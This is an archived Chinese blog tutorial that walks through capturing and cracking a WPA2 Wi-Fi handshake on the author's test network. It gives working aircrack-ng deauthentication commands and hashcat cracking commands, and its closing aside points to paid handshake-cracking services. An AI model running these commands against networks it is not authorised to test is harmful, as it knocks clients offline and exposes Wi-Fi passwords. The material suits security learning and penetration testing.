---
title: 使用Kali-Linux和外置网卡捕获并爆破WPA2握手包
author: Lunatic
blog_name: Lunatic BLOG
blog_url: https://goodlunatic.github.io/
source_url: https://goodlunatic.github.io/posts/64b0fb7
published_at: '2026-05-26'
archived_at: '2026-12-29'
category: 14-hardware-iot-ics
tags:
- Skills
summary: 很早就想复现的一个实验，最近刚刚好想起来
license: 版权归原作者所有
content_hash: sha256:8f64c885a51741e2db95569e5a7f43d65cfa40a5bce279c4f6c1f931a1bb2aea
---

> **原文标题**：使用Kali-Linux和外置网卡捕获并爆破WPA2握手包
> **作者 / 博客**：Lunatic（[Lunatic BLOG](https://goodlunatic.github.io/)）
> **原文链接**：<https://goodlunatic.github.io/posts/64b0fb7>
> **发布日期**：2026-05-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**很早就想复现的一个实验，最近刚刚好想起来**

## 系统环境

宿主机: Windows10

GPU：NVDIA GeForce RTX 4070TI

虚拟机软件：VMware Workstation 17 Pro

虚拟机镜像：kali-linux 2025.3

外置无线网卡：NT-AX1800M(USB3.0-WiFi6免驱版)

## 实验步骤

启动kali虚拟机，因为我这个网卡是免驱的，直接插上去就行

但是要注意，由于是USB3，因此需要在VMware的设置里把USB的兼容性改成USB3.1

![/posts/64b0fb7/imgs/image-20260526110742784.png](./images/01.webp)

设置完成后将网卡连接至kali虚拟机，然后在终端输入`ifconfig`命令

如果能看到 `wlan0`，说明网卡已经被系统成功识别了

![/posts/64b0fb7/imgs/image-20260526110945568.png](./images/02.webp)

确认网卡正常后，我们使用`airmon-ng`开启网卡的监听模式（注意这里要使用root权限运行）

```bash
airmon-ng start wlan0
```

![/posts/64b0fb7/imgs/image-20260526111213665.png](./images/03.webp)

当网卡的名称显示为`wlan0mon`，说明监听模式开启成功

![/posts/64b0fb7/imgs/image-20260526111233291.png](./images/04.webp)

然后我们可以用`airodump-ng` 先去扫描一下当前环境中的WiFi网络

```
airodump-ng wlan0mon --band abg
# wlan0mon：处于监听模式的无线网卡接口名（根据你之前的输出，你的接口名是 wlan0mon）。
# --band a：指定扫描 5GHz 频段。a 代表 802.11a，即 5GHz 网络的标准。
# --band abg：指定扫描 2.4GHz（b/g）和 5GHz（a）的所有频道。
```

![/posts/64b0fb7/imgs/image-20260526111624899.png](./images/05.webp)

发现可以成功扫到我们的测试WiFi：`openwrt-204`

然后我们开始尝试监听这个WiFi

```
airodump-ng -c 11 --bssid xx:xx:xx:xx:xx:xx -w hack wlan0mon

# -c 11	     	         强制网卡只监听信道 11，不跳频。必须与目标 AP 的信道一致
# --bssid		         过滤只显示该 BSSID 的 AP 及其客户端，忽略其他网络
# xx:xx:xx:xx:xx:xx	     目标 AP 的 MAC
# -w hack	             输出文件前缀，生成 hack-01.cap、hack-01.csv 等文件
# wlan0mon	             网卡接口名，处于监听模式的无线网卡
```

可以监听到它当前是有设备连接的

![/posts/64b0fb7/imgs/image-20260526113302057.png](./images/06.webp)

所以我们可以使用以下命令，发起Deauth攻击，从而获取WPA2的握手包

> D**eauth 攻击的原理:**
>
> **正常流程:**
>
> 1. 客户端连接到 AP
> 2. 客户端想断开时，发送 Deauth 帧给 AP
> 3. AP 收到后，断开该客户端的连接
>
> **攻击原理:**
>
> 1. aireplay-ng 伪造一个来自 AP 的 Deauth 帧
> 2. 客户端收到后，以为 AP 让它断开
> 3. 客户端被迫断线
> 4. 客户端自动重连（重新进行 4 次握手）
> 5. airodump-ng 趁机捕获握手包

```
aireplay-ng -0 3 -a xx:xx:xx:xx:xx:xx -c xx:xx:xx:xx:xx:xx wlan0mon

# -0	    攻击模式 0 = Deauthentication（反认证/踢下线攻击）
# 3	        发送次数
# -a	    AP 的 BSSID（目标接入点的 MAC 地址）
# -c	    客户端的 STATION MAC（目标设备的 MAC 地址）
# wlan0mon	网卡接口名称（处于监听模式）
```

![/posts/64b0fb7/imgs/image-20260526113747693.png](./images/07.webp)

看到终端输出 `[WPA handshake: xx:xx:xx:xx:xx:xx]` 就说明握手包捕获成功了

然后我们用以下命令把捕获到的`.cap`文件转为`.hc22000`格式

```bash
hcxpcapngtool -o hash.hc22000 hack-01.cap
```

最后使用如下命令，调用`hashcat`爆破即可得到测试WiFI的连接密码

```
# 使用字典爆破
hashcat -m 22000 hash.hc22000 rockyou.txt
# 使用掩码爆破
hashcat -m 22000 -a 3 hash.hc22000 '?d?d?d?d?d?d?d?d'
```

![/posts/64b0fb7/imgs/image-20260526125826380.png](./images/08.webp)

> 一些题外话：
>
> 如果想要测试的WiFi是CMCC、ChinaNet、CU开头的话，捕获的包是光猫包，这个的密码一般都比较复杂
>
> 如果本地算力或者字典资源欠缺的话，也可以到某平台上找代跑，关键词搜 `WPA代跑`、`握手包代跑` 即可
>
> 一般的`WPA/WPA2`握手包代跑大概在 ¥5-¥8 左右，光猫包的话就更贵一点，大概在 ¥40-¥80+
